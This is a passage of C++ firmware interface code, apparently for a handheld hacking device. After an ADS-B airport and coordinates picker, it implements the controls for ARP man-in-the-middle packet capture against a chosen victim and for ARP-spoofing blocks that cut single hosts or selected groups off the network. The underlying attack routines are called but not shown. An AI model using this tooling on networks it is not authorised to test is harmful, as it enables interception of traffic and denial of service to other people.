    lv_label_set_text(lbl_c, "CANCEL");
    lv_obj_set_style_text_color(lbl_c, lv_color_hex(0xFF3300), 0);
    lv_obj_center(lbl_c);

    lv_obj_t *btn_save = lv_button_create(adsb_coords_modal);
    lv_obj_set_size(btn_save, 165, 40);
    lv_obj_set_pos(btn_save, 220, SAFE_TOP + 165);
    lv_obj_set_style_bg_color(btn_save, BG, 0);
    lv_obj_set_style_border_color(btn_save, G, 0);
    lv_obj_set_style_border_width(btn_save, 1, 0);
    lv_obj_set_style_radius(btn_save, 8, 0);
    lv_obj_add_event_cb(btn_save, coords_save_btn_cb, LV_EVENT_CLICKED, nullptr);

    lv_obj_t *lbl_s = lv_label_create(btn_save);
    lv_label_set_text(lbl_s, "SAVE & TRACK");
    lv_obj_set_style_text_color(lbl_s, G, 0);
    lv_obj_center(lbl_s);
#endif

    kb_coords = lv_keyboard_create(adsb_coords_modal);

    static const char * kb_map[] = {
        "1", "2", "3", LV_SYMBOL_BACKSPACE, "\n",
        "4", "5", "6", ".", "\n",
        "7", "8", "9", ",", "\n",
        "-", "0", LV_SYMBOL_CLOSE, LV_SYMBOL_OK, ""
    };

    static const lv_buttonmatrix_ctrl_t kb_ctrl[] = {
        (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)(LV_BUTTONMATRIX_CTRL_CHECKED | 1),
        (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1,
        (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1,
        (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)1, (lv_buttonmatrix_ctrl_t)(LV_BUTTONMATRIX_CTRL_NO_REPEAT | LV_BUTTONMATRIX_CTRL_CLICK_TRIG | LV_BUTTONMATRIX_CTRL_CHECKED | 1), (lv_buttonmatrix_ctrl_t)(LV_BUTTONMATRIX_CTRL_NO_REPEAT | LV_BUTTONMATRIX_CTRL_CLICK_TRIG | LV_BUTTONMATRIX_CTRL_CHECKED | 1)
    };

    lv_keyboard_set_map(kb_coords, LV_KEYBOARD_MODE_USER_1, kb_map, kb_ctrl);
    lv_keyboard_set_mode(kb_coords, LV_KEYBOARD_MODE_USER_1);

    lv_keyboard_set_textarea(kb_coords, ta_custom_lat);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_align(kb_coords, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(kb_coords, 312, 120);
    lv_obj_set_pos(kb_coords, 4, 48);
    lv_obj_set_align(ta_custom_lat, LV_ALIGN_TOP_LEFT);
    lv_obj_set_size(ta_custom_lat, 154, 22);
    lv_obj_set_pos(ta_custom_lat, 4, 22);
    lv_obj_set_style_border_color(ta_custom_lat, lv_color_hex(0xFFCC00), 0);
    lv_obj_set_style_border_width(ta_custom_lat, 2, 0);
    lv_obj_set_style_text_font(ta_custom_lat, &tembed_font_bold_12, 0);
    lv_obj_set_style_pad_all(ta_custom_lat, 2, 0);
    lv_group_remove_obj(ta_custom_lon);
    style_pipboy_keyboard(kb_coords, ta_custom_lat);
    lv_obj_add_event_cb(kb_coords, [](lv_event_t *ev) {
        lv_event_code_t c = lv_event_get_code(ev);
        lv_obj_t *k = lv_event_get_target_obj(ev);
        if (c == LV_EVENT_READY) {
            if (lv_keyboard_get_textarea(k) == ta_custom_lat && ta_custom_lon) {
                lv_obj_set_style_border_color(ta_custom_lat, D, 0);
                lv_obj_set_style_border_width(ta_custom_lat, 1, 0);
                lv_obj_set_style_border_color(ta_custom_lon, lv_color_hex(0xFFCC00), 0);
                lv_obj_set_style_border_width(ta_custom_lon, 2, 0);
                lv_keyboard_set_textarea(k, ta_custom_lon);
            } else {
                coords_save_btn_cb(nullptr);
            }
        } else if (c == LV_EVENT_CANCEL) {
            coords_cancel_btn_cb(nullptr);
        }
    }, LV_EVENT_ALL, nullptr);
    tembed_focus_keyboard(kb_coords, true);
#else
    lv_obj_set_size(kb_coords, 410, 220);
    lv_obj_align(kb_coords, LV_ALIGN_BOTTOM_MID, 0, 0);

    lv_obj_set_style_bg_color(kb_coords, BG, 0);
    lv_obj_set_style_bg_opa(kb_coords, LV_OPA_COVER, 0);
    lv_obj_set_style_bg_color(kb_coords, BG, LV_PART_ITEMS);
    lv_obj_set_style_text_color(kb_coords, G, LV_PART_ITEMS);
    lv_obj_set_style_border_color(kb_coords, D, LV_PART_ITEMS);
    lv_obj_set_style_border_width(kb_coords, 1, LV_PART_ITEMS);
    lv_obj_set_style_radius(kb_coords, 0, LV_PART_ITEMS);
    lv_obj_set_style_text_font(kb_coords, &lv_font_montserrat_16, LV_PART_ITEMS);

    lv_obj_add_event_cb(kb_coords, [](lv_event_t* ev) {
        lv_event_code_t c = lv_event_get_code(ev);
        if (c == LV_EVENT_READY) {
            coords_save_btn_cb(nullptr);
        } else if (c == LV_EVENT_CANCEL) {
            coords_cancel_btn_cb(nullptr);
        }
    }, LV_EVENT_ALL, nullptr);
#endif
}

static void adsb_btn_cb(lv_event_t *e) {
    (void)e; haptic_click();
    if (adsb_airport_modal) { lv_obj_delete(adsb_airport_modal); adsb_airport_modal = nullptr; }

    String tz = time_sync_get_timezone();

    adsb_airport_modal = lv_obj_create(scr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_remove_style_all(adsb_airport_modal);
    lv_obj_set_size(adsb_airport_modal, 320, 170);
    lv_obj_set_pos(adsb_airport_modal, 0, 0);
    lv_obj_set_style_bg_color(adsb_airport_modal, BG, 0);
    lv_obj_set_style_bg_opa(adsb_airport_modal, LV_OPA_COVER, 0);
    lv_obj_clear_flag(adsb_airport_modal, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t* hdr = lv_label_create(adsb_airport_modal);
    lv_label_set_text(hdr, "SELECT AIRPORT");
    lv_obj_set_style_text_color(hdr, G, 0);
    lv_obj_set_style_text_font(hdr, &tembed_font_bold_14, 0);
    lv_obj_set_pos(hdr, 4, 4);

    lv_obj_t* btn_coords = tembed_make_btn(adsb_airport_modal, 84, 20, "COORDS", adsb_coords_btn_cb);
    lv_obj_set_pos(btn_coords, 200, 2);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_coords, 0), &tembed_font_bold_12, 0);

    lv_obj_t* btn_x = tembed_make_btn(adsb_airport_modal, 26, 20, LV_SYMBOL_CLOSE, adsb_modal_close_cb);
    lv_obj_set_pos(btn_x, 290, 2);
    lv_obj_set_style_border_color(btn_x, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_color(lv_obj_get_child(btn_x, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_x, 0), &tembed_font_bold_12, 0);

    lv_obj_t* list = lv_list_create(adsb_airport_modal);
    lv_obj_set_size(list, 312, 136);
    lv_obj_set_pos(list, 4, 24);
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_color(list, D, 0);
    lv_obj_set_style_border_width(list, 1, 0);
    lv_obj_set_style_pad_all(list, 2, 0);
    lv_obj_set_style_pad_row(list, 2, 0);

    lv_obj_t* first_btn = nullptr;
    int matched = 0;
    for (int i = 0; i < AIRPORT_DB_COUNT; i++) {
        if (tz == airport_db[i].tz_match) {
            lv_obj_t* b = lv_list_add_button(list, LV_SYMBOL_RIGHT, airport_db[i].name);
            lv_obj_set_height(b, 26);
            lv_obj_set_style_bg_color(b, BG, 0);
            lv_obj_set_style_text_color(lv_obj_get_child(b, 1), G, 0);
            lv_obj_set_style_text_font(lv_obj_get_child(b, 1), &tembed_font_bold_12, 0);
            lv_obj_set_style_pad_ver(b, 2, 0);
            lv_obj_add_event_cb(b, adsb_airport_select_cb, LV_EVENT_CLICKED, (void*)(intptr_t)i);
            tembed_style_focus(b);
            if (!first_btn) first_btn = b;
            matched++;
        }
    }
    if (matched == 0) {
        for (int i = 0; i < AIRPORT_DB_COUNT; i++) {
            lv_obj_t* b = lv_list_add_button(list, LV_SYMBOL_RIGHT, airport_db[i].name);
            lv_obj_set_height(b, 26);
            lv_obj_set_style_bg_color(b, BG, 0);
            lv_obj_set_style_text_color(lv_obj_get_child(b, 1), D, 0);
            lv_obj_set_style_text_font(lv_obj_get_child(b, 1), &tembed_font_bold_12, 0);
            lv_obj_set_style_pad_ver(b, 2, 0);
            lv_obj_add_event_cb(b, adsb_airport_select_cb, LV_EVENT_CLICKED, (void*)(intptr_t)i);
            tembed_style_focus(b);
            if (!first_btn) first_btn = b;
        }
    }
    tembed_focus_obj(first_btn ? first_btn : btn_coords);
#else
    lv_obj_set_size(adsb_airport_modal, 390, 440);
    lv_obj_align(adsb_airport_modal, LV_ALIGN_CENTER, 0, 0);
    lv_obj_set_style_bg_color(adsb_airport_modal, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(adsb_airport_modal, G, 0);
    lv_obj_set_style_border_width(adsb_airport_modal, 2, 0);
    lv_obj_set_style_radius(adsb_airport_modal, 20, 0);

    lv_obj_t* hdr = lv_label_create(adsb_airport_modal);
    lv_label_set_text(hdr, "SELECT AIRPORT");
    lv_obj_set_style_text_color(hdr, G, 0);
    lv_obj_set_style_text_font(hdr, &lv_font_montserrat_18, 0);
    lv_obj_align(hdr, LV_ALIGN_TOP_MID, 0, 10);

    lv_obj_t* list = lv_list_create(adsb_airport_modal);
    lv_obj_set_size(list, 370, 330);
    lv_obj_align(list, LV_ALIGN_BOTTOM_MID, 0, -10);
    lv_obj_set_style_bg_color(list, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_width(list, 0, 0);

    lv_obj_t* cancel = lv_list_add_button(list, nullptr, "[ CANCEL ]");
    lv_obj_set_style_bg_color(cancel, lv_color_hex(0x000000), 0);
    lv_obj_set_style_text_color(lv_obj_get_child(cancel, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_add_event_cb(cancel, adsb_modal_close_cb, LV_EVENT_CLICKED, nullptr);

    int matched = 0;
    for (int i = 0; i < AIRPORT_DB_COUNT; i++) {
        if (tz == airport_db[i].tz_match) {
            lv_obj_t* b = lv_list_add_button(list, LV_SYMBOL_RIGHT, airport_db[i].name);
            lv_obj_set_style_bg_color(b, lv_color_hex(0x000000), 0);
            lv_obj_set_style_text_color(lv_obj_get_child(b, 1), G, 0);
            lv_obj_set_style_text_font(lv_obj_get_child(b, 1), &lv_font_montserrat_16, 0);
            lv_obj_add_event_cb(b, adsb_airport_select_cb, LV_EVENT_CLICKED, (void*)(intptr_t)i);
            matched++;
        }
    }
    if (matched == 0) {
        for (int i = 0; i < AIRPORT_DB_COUNT; i++) {
            lv_obj_t* b = lv_list_add_button(list, LV_SYMBOL_RIGHT, airport_db[i].name);
            lv_obj_set_style_bg_color(b, lv_color_hex(0x000000), 0);
            lv_obj_set_style_text_color(lv_obj_get_child(b, 1), D, 0);
            lv_obj_set_style_text_font(lv_obj_get_child(b, 1), &lv_font_montserrat_16, 0);
            lv_obj_add_event_cb(b, adsb_airport_select_cb, LV_EVENT_CLICKED, (void*)(intptr_t)i);
        }
    }

    lv_obj_t* btn_coords = lv_button_create(adsb_airport_modal);
    lv_obj_set_size(btn_coords, 240, 40);
    lv_obj_align(btn_coords, LV_ALIGN_TOP_MID, 0, 40);
    lv_obj_set_style_bg_color(btn_coords, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_coords, D, 0);
    lv_obj_set_style_border_width(btn_coords, 1, 0);
    lv_obj_set_style_radius(btn_coords, 8, 0);
    lv_obj_add_event_cb(btn_coords, adsb_coords_btn_cb, LV_EVENT_CLICKED, nullptr);
    lv_obj_move_to_index(btn_coords, -1);

    lv_obj_t* lbl_coords = lv_label_create(btn_coords);
    lv_label_set_text(lbl_coords, "ENTER COORDINATES");
    lv_obj_set_style_text_color(lbl_coords, G, 0);
    lv_obj_center(lbl_coords);
#endif
}

static void mitm_log_append(const char* line) {

    char tmp[512];
    snprintf(tmp, sizeof(tmp), "%s\n%s", line, mitm_log_buf);

    tmp[sizeof(mitm_log_buf) - 1] = '\0';
    strncpy(mitm_log_buf, tmp, sizeof(mitm_log_buf) - 1);
}

static void mitm_destroy_overlay(void) {
    if (mitm_update_timer) {
        lv_timer_delete(mitm_update_timer);
        mitm_update_timer = nullptr;
    }
    if (mitm_overlay) {
        lv_obj_delete(mitm_overlay);
        mitm_overlay = nullptr;
    }
    mitm_lbl_victim    = nullptr;
    mitm_lbl_gw        = nullptr;
    mitm_lbl_stats     = nullptr;
    mitm_lbl_log       = nullptr;
    mitm_btn_startstop = nullptr;
    mitm_lbl_btn       = nullptr;
    mitm_btn_block       = nullptr;
    mitm_lbl_block       = nullptr;
    mitm_btn_block_grp   = nullptr;
    mitm_lbl_block_grp   = nullptr;
}

static void mitm_update_cb(lv_timer_t*) {
    if (!mitm_overlay) return;

    ArpMitmStats stats;
    recon_arp_mitm_get_stats(&stats);

    uint32_t h = stats.elapsed_sec / 3600;
    uint32_t m = (stats.elapsed_sec % 3600) / 60;
    uint32_t s = stats.elapsed_sec % 60;

    char stats_buf[200];
    snprintf(stats_buf, sizeof(stats_buf),
        "PKT: %lu   SIZE: %s%.1f KB\n"
        "ARP TX: %lu   TIME: %02lu:%02lu:%02lu\n"
        "FILE: %s",
        stats.packets_captured,
        stats.bytes_captured > 1024 ? "" : "",
        stats.bytes_captured / 1024.0f,
        stats.arp_sends, h, m, s,
        stats.save_path[0] ? stats.save_path : "---");

    if (mitm_lbl_stats) lv_label_set_text(mitm_lbl_stats, stats_buf);

    static char last_summary[64] = "";
    if (stats.last_summary[0] && strcmp(stats.last_summary, last_summary) != 0) {
        strncpy(last_summary, stats.last_summary, sizeof(last_summary) - 1);
        mitm_log_append(last_summary);
        if (mitm_lbl_log) lv_label_set_text(mitm_lbl_log, mitm_log_buf);
    }

    if (mitm_lbl_btn) {
        lv_label_set_text(mitm_lbl_btn,
            recon_is_arp_mitm_active() ? "STOP MITM" : "START MITM");
        lv_obj_set_style_text_color(mitm_lbl_btn,
            recon_is_arp_mitm_active() ? lv_color_hex(0xFF3300) : G, 0);
    }
    if (mitm_btn_startstop) {
        lv_obj_set_style_border_color(mitm_btn_startstop,
            recon_is_arp_mitm_active() ? lv_color_hex(0xFF3300) : G, 0);
    }

    bool block_on = recon_is_arp_block_active();
    if (mitm_lbl_block) {
        lv_label_set_text(mitm_lbl_block, block_on ? "BLOCK: ON" : "BLOCK CONN.");
        lv_obj_set_style_text_color(mitm_lbl_block,
            block_on ? lv_color_hex(0xFF3300) : lv_color_hex(0xFF9900), 0);
    }
    if (mitm_btn_block) {
        lv_obj_set_style_border_color(mitm_btn_block,
            block_on ? lv_color_hex(0xFF3300) : lv_color_hex(0xFF9900), 0);
    }

    bool grp_on = recon_is_arp_block_grp_active();
    if (mitm_lbl_block_grp) {
        lv_label_set_text(mitm_lbl_block_grp, grp_on ? "GRP: ON" : "BLOCK GRP");
        lv_obj_set_style_text_color(mitm_lbl_block_grp,
            grp_on ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    }
    if (mitm_btn_block_grp) {
        lv_obj_set_style_border_color(mitm_btn_block_grp,
            grp_on ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    }
}

static void mitm_startstop_cb(lv_event_t* e) {
    (void)e;
    haptic_click();
    if (recon_is_arp_mitm_active()) {

        arp_mitm_stop();
        if (mitm_lbl_stats) {
            char buf[80];
            ArpMitmStats st;
            recon_arp_mitm_get_stats(&st);
            snprintf(buf, sizeof(buf), "STOPPED. %lu pkts saved to:\n%s",
                     st.packets_captured, st.save_path);
            lv_label_set_text(mitm_lbl_stats, buf);
        }
    } else {
        strncpy(mitm_log_buf, "AWAITING TRAFFIC...\n", sizeof(mitm_log_buf) - 1);
        if (mitm_lbl_log) lv_label_set_text(mitm_lbl_log, mitm_log_buf);
        recon_request_arp_mitm(mitm_victim_ip, mitm_victim_mac,
                                mitm_gw_ip,    mitm_gw_mac);
    }
}

static void mitm_close_cb(lv_event_t* e) {
    (void)e;
    haptic_click();
    recon_stop_arp_mitm();
    recon_stop_arp_block();
    recon_stop_arp_block_grp();
    mitm_destroy_overlay();
}

static void mitm_block_cb(lv_event_t* e) {
    (void)e;
    haptic_click();
    if (recon_is_arp_block_active()) {

        recon_stop_arp_block();
    } else {

        recon_request_arp_block(mitm_victim_ip, mitm_victim_mac,
                                 mitm_gw_ip,    mitm_gw_mac);
    }
}

static lv_obj_t*  grp_overlay        = nullptr;
static lv_obj_t*  grp_list_panel     = nullptr;
static lv_obj_t*  grp_btn_toggle     = nullptr;
static lv_obj_t*  grp_lbl_toggle     = nullptr;
static lv_obj_t*  grp_lbl_scan_info  = nullptr;
static bool       grp_checked[MAX_ARP_RESULTS] = {false};
static lv_obj_t*  grp_row_objs[MAX_ARP_RESULTS] = {nullptr};
static lv_timer_t* grp_update_timer   = nullptr;
static bool       grp_scan_triggered = false;

static void grp_overlay_refresh_list(void);

static void grp_close_cb(lv_event_t* e) {
    (void)e;
    haptic_click();
    if (recon_is_arp_block_grp_active()) {
        recon_stop_arp_block_grp();
    }
    if (grp_update_timer) {
        lv_timer_delete(grp_update_timer);
        grp_update_timer = nullptr;
    }
    if (grp_overlay) {
        lv_obj_delete(grp_overlay);
        grp_overlay = nullptr;
    }

    recon_stop_arp_mitm();
    if (scr) lv_obj_invalidate(scr);
}

static void grp_toggle_all_cb(lv_event_t* e) {
    bool val = (bool)(intptr_t)lv_event_get_user_data(e);
    haptic_click();
    int ac = recon_arp_count();
    for (int i = 0; i < ac && i < MAX_ARP_RESULTS; i++) {
        grp_checked[i] = val;
    }
    grp_overlay_refresh_list();
}

static void grp_rescan_cb(lv_event_t* e) {
    (void)e;
    haptic_click();
    if (recon_is_arp_block_grp_active()) {
        recon_stop_arp_block_grp();
    }
    if (grp_lbl_scan_info) {
        lv_label_set_text(grp_lbl_scan_info, "SCANNING NETWORK (ARP)...");
        lv_obj_set_style_text_color(grp_lbl_scan_info, lv_color_hex(0x00FFFF), 0);
    }
    memset(grp_checked, 0, sizeof(grp_checked));
    recon_request_arp_scan();
    grp_scan_triggered = true;
}

static void grp_item_toggle_cb(lv_event_t* e) {
    int idx = (int)(intptr_t)lv_event_get_user_data(e);
    haptic_click();
    if (idx >= 0 && idx < MAX_ARP_RESULTS) {
        grp_checked[idx] = !grp_checked[idx];
    }
    grp_overlay_refresh_list();
}

static void grp_toggle_block_cb(lv_event_t* e) {
    (void)e;
    haptic_click();

    if (recon_is_arp_block_grp_active()) {

        recon_stop_arp_block_grp();
        if (grp_lbl_toggle) {
            lv_label_set_text(grp_lbl_toggle, "[ START GROUP BLOCK ]");
            lv_obj_set_style_text_color(grp_lbl_toggle, lv_color_hex(0x00FFFF), 0);
        }
        if (grp_btn_toggle) {
            lv_obj_set_style_border_color(grp_btn_toggle, lv_color_hex(0x00FFFF), 0);
        }
    } else {

        int ac = recon_arp_count();
        ArpBlockTarget targets[BLOCK_GRP_MAX];
        int tcount = 0;

        for (int i = 0; i < ac && i < MAX_ARP_RESULTS && tcount < BLOCK_GRP_MAX; i++) {
            if (!grp_checked[i]) continue;
            const ArpDevice* d = recon_get_arp_device(i);
            if (!d) continue;

            sscanf(d->ip, "%hhu.%hhu.%hhu.%hhu",
                   &targets[tcount].victim_ip[0], &targets[tcount].victim_ip[1],
                   &targets[tcount].victim_ip[2], &targets[tcount].victim_ip[3]);
            unsigned int m[6];
            if (sscanf(d->mac, "%x:%x:%x:%x:%x:%x",
                       &m[0],&m[1],&m[2],&m[3],&m[4],&m[5]) == 6) {
                for (int j = 0; j < 6; j++) targets[tcount].victim_mac[j] = (uint8_t)m[j];
            }
            tcount++;
        }

        if (tcount > 0) {
            IPAddress gw = WiFi.gatewayIP();
            char gw_ip_str[16];
            snprintf(gw_ip_str, sizeof(gw_ip_str), "%d.%d.%d.%d", gw[0], gw[1], gw[2], gw[3]);
            char gw_mac_str[18] = "FF:FF:FF:FF:FF:FF";
            for (int i = 0; i < ac; i++) {
                const ArpDevice* dev = recon_get_arp_device(i);
                if (dev && strcmp(dev->ip, gw_ip_str) == 0) {
                    strncpy(gw_mac_str, dev->mac, sizeof(gw_mac_str) - 1);
                    break;
                }
            }
            recon_request_arp_block_grp(targets, tcount, gw_ip_str, gw_mac_str);
            if (grp_lbl_toggle) {
                lv_label_set_text(grp_lbl_toggle, "[ STOP GROUP BLOCK ]");
                lv_obj_set_style_text_color(grp_lbl_toggle, lv_color_hex(0xFF3300), 0);
            }
            if (grp_btn_toggle) {
                lv_obj_set_style_border_color(grp_btn_toggle, lv_color_hex(0xFF3300), 0);
            }
        }
    }
    grp_overlay_refresh_list();
}

static void grp_overlay_refresh_list(void) {
    if (!grp_list_panel) return;
    lv_obj_clean(grp_list_panel);

    int ac = recon_arp_count();
    bool is_active = recon_is_arp_block_grp_active();

    if (grp_lbl_scan_info) {
        char sbuf[64];
        snprintf(sbuf, sizeof(sbuf), "FOUND: %d HOSTS %s", ac,
                 is_active ? "| STATUS: BLOCKING ACTIVE" : "");
        lv_label_set_text(grp_lbl_scan_info, sbuf);
        lv_obj_set_style_text_color(grp_lbl_scan_info,
            is_active ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    }

    if (ac == 0) {
        lv_obj_t* btn_empty = lv_list_add_button(grp_list_panel, nullptr, "  Scanning network for hosts...");
        lv_obj_set_style_bg_color(btn_empty, lv_color_hex(0x000000), 0);
        lv_obj_set_style_border_width(btn_empty, 0, 0);
        lv_obj_t* lbl_e = lv_obj_get_child(btn_empty, 0);
        if (lbl_e) {
            lv_obj_set_style_text_color(lbl_e, D, 0);
            lv_obj_set_style_text_font(lbl_e, &lv_font_montserrat_14, 0);
        }
        return;
    }

    for (int i = 0; i < ac && i < MAX_ARP_RESULTS; i++) {
        const ArpDevice* d = recon_get_arp_device(i);
        if (!d) continue;

        bool chk = grp_checked[i];

        char text[80];
        snprintf(text, sizeof(text), "%s  %-15s  %s",
                 chk ? "[X]" : "[   ]", d->ip, d->vendor);

        lv_obj_t* btn = lv_list_add_button(grp_list_panel, nullptr, text);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_height(btn, 24);
        lv_obj_set_style_pad_ver(btn, 1, 0);
        lv_obj_set_style_pad_hor(btn, 4, 0);
        tembed_style_focus(btn);
#else
        lv_obj_set_height(btn, 30);
        lv_obj_set_style_pad_ver(btn, 3, 0);
        lv_obj_set_style_pad_hor(btn, 8, 0);
#endif
        lv_obj_set_style_radius(btn, 3, 0);
        lv_obj_set_style_border_width(btn, 1, 0);

        lv_obj_t* lbl = lv_obj_get_child(btn, 0);

        if (is_active && chk) {
            lv_obj_set_style_bg_color(btn, lv_color_hex(0x380000), 0);
            lv_obj_set_style_border_color(btn, lv_color_hex(0xFF3300), 0);
            if (lbl) lv_obj_set_style_text_color(lbl, lv_color_hex(0xFF5555), 0);
        } else if (chk) {
            lv_obj_set_style_bg_color(btn, lv_color_hex(0x002828), 0);
            lv_obj_set_style_border_color(btn, lv_color_hex(0x00FFFF), 0);
            if (lbl) lv_obj_set_style_text_color(lbl, lv_color_hex(0x00FFFF), 0);
        } else {
            lv_obj_set_style_bg_color(btn, lv_color_hex(0x0d0d0d), 0);
            lv_obj_set_style_border_color(btn, lv_color_hex(0x222222), 0);
            if (lbl) lv_obj_set_style_text_color(lbl, G, 0);
        }

#ifdef ARDUINO_T_EMBED_CC1101
        if (lbl) lv_obj_set_style_text_font(lbl, &tembed_font_bold_12, 0);
#else
        if (lbl) lv_obj_set_style_text_font(lbl, &lv_font_montserrat_14, 0);
#endif
        lv_obj_add_event_cb(btn, grp_item_toggle_cb, LV_EVENT_CLICKED, (void*)(intptr_t)i);
    }
}

static void grp_timer_cb(lv_timer_t*) {
    if (!grp_overlay) return;
    if (recon_is_arp_scanning()) {
        if (grp_lbl_scan_info) {
            char pbuf[48];
            snprintf(pbuf, sizeof(pbuf), "SCANNING... %d/254 (FOUND: %d)",
                     recon_arp_scan_progress(), recon_arp_count());
            lv_label_set_text(grp_lbl_scan_info, pbuf);
            lv_obj_set_style_text_color(grp_lbl_scan_info, lv_color_hex(0x00FFFF), 0);
        }
    } else if (grp_scan_triggered) {
        grp_scan_triggered = false;
        haptic_success();
        grp_overlay_refresh_list();
    }
}

static void open_dedicated_group_block_overlay(void) {

    arp_mitm_stop();
    arp_block_stop();
    mitm_destroy_overlay();

    if (grp_overlay) {
        lv_obj_delete(grp_overlay);
        grp_overlay = nullptr;
    }

    grp_overlay = lv_obj_create(lv_layer_top());
    lv_obj_remove_style_all(grp_overlay);
    lv_obj_set_size(grp_overlay, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_pos(grp_overlay, 0, 0);
    lv_obj_set_style_bg_color(grp_overlay, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(grp_overlay, LV_OPA_COVER, 0);
    lv_obj_clear_flag(grp_overlay, LV_OBJ_FLAG_SCROLLABLE);

#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_t* lbl_title = lv_label_create(grp_overlay);
    lv_label_set_text(lbl_title, "[ GRP ]");
    lv_obj_set_style_text_font(lbl_title, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(lbl_title, lv_color_hex(0x00FFFF), 0);
    lv_obj_set_pos(lbl_title, 4, 4);

    lv_obj_t* btn_all = tembed_make_btn(grp_overlay, 38, 18, "ALL", grp_toggle_all_cb, (void*)(intptr_t)1);
    lv_obj_set_pos(btn_all, 66, 2);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_all, 0), &tembed_font_bold_12, 0);

    lv_obj_t* btn_none = tembed_make_btn(grp_overlay, 44, 18, "NONE", grp_toggle_all_cb, (void*)(intptr_t)0);
    lv_obj_set_pos(btn_none, 108, 2);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_none, 0), &tembed_font_bold_12, 0);

    lv_obj_t* btn_scan = tembed_make_btn(grp_overlay, 52, 18, "SCAN", grp_rescan_cb);
    lv_obj_set_pos(btn_scan, 156, 2);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_scan, 0), &tembed_font_bold_12, 0);

    lv_obj_t* btn_close = tembed_make_btn(grp_overlay, 48, 18, "CLOSE", grp_close_cb);
    lv_obj_set_pos(btn_close, 268, 2);
    lv_obj_set_style_border_color(btn_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_color(lv_obj_get_child(btn_close, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_close, 0), &tembed_font_bold_12, 0);

    grp_lbl_scan_info = lv_label_create(grp_overlay);
    lv_label_set_text(grp_lbl_scan_info, "LOADING HOSTS...");
    lv_obj_set_style_text_font(grp_lbl_scan_info, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(grp_lbl_scan_info, lv_color_hex(0x00FFFF), 0);
    lv_obj_set_pos(grp_lbl_scan_info, 4, 22);

    grp_list_panel = lv_list_create(grp_overlay);
    lv_obj_set_size(grp_list_panel, 312, 98);
    lv_obj_set_pos(grp_list_panel, 4, 36);
    lv_obj_set_style_bg_color(grp_list_panel, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(grp_list_panel, lv_color_hex(0x00FFFF), 0);
    lv_obj_set_style_border_width(grp_list_panel, 1, 0);
    lv_obj_set_style_radius(grp_list_panel, 4, 0);
    lv_obj_set_style_pad_all(grp_list_panel, 2, 0);
    lv_obj_set_style_pad_row(grp_list_panel, 2, 0);

    bool is_active = recon_is_arp_block_grp_active();
    grp_btn_toggle = tembed_make_btn(grp_overlay, 312, 24,
        is_active ? "[ STOP GROUP BLOCK ]" : "[ START GROUP BLOCK ]", grp_toggle_block_cb);
    lv_obj_set_pos(grp_btn_toggle, 4, 138);
    lv_obj_set_style_border_color(grp_btn_toggle,
        is_active ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    grp_lbl_toggle = lv_obj_get_child(grp_btn_toggle, 0);
    lv_obj_set_style_text_color(grp_lbl_toggle,
        is_active ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    tembed_focus_obj(btn_close);
#else
    lv_obj_t* lbl_title = lv_label_create(grp_overlay);
    lv_label_set_text(lbl_title, "[ GROUP BLOCK MANAGER ]");
    lv_obj_set_style_text_font(lbl_title, &lv_font_montserrat_18, 0);
    lv_obj_set_style_text_color(lbl_title, lv_color_hex(0x00FFFF), 0);
    lv_obj_align(lbl_title, LV_ALIGN_TOP_MID, -40, SAFE_TOP + 6);

    lv_obj_t* btn_close = lv_button_create(grp_overlay);
    lv_obj_set_size(btn_close, 74, 32);
    lv_obj_set_pos(btn_close, 410 - SAFE_RIGHT - 74, SAFE_TOP + 3);
    lv_obj_set_style_bg_color(btn_close, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 6, 0);
    lv_obj_add_event_cb(btn_close, grp_close_cb, LV_EVENT_CLICKED, nullptr);
    lv_obj_t* lbl_close = lv_label_create(btn_close);
    lv_label_set_text(lbl_close, "CLOSE");
    lv_obj_set_style_text_color(lbl_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(lbl_close, &lv_font_montserrat_14, 0);
    lv_obj_center(lbl_close);

    grp_lbl_scan_info = lv_label_create(grp_overlay);
    lv_label_set_text(grp_lbl_scan_info, "LOADING HOSTS...");
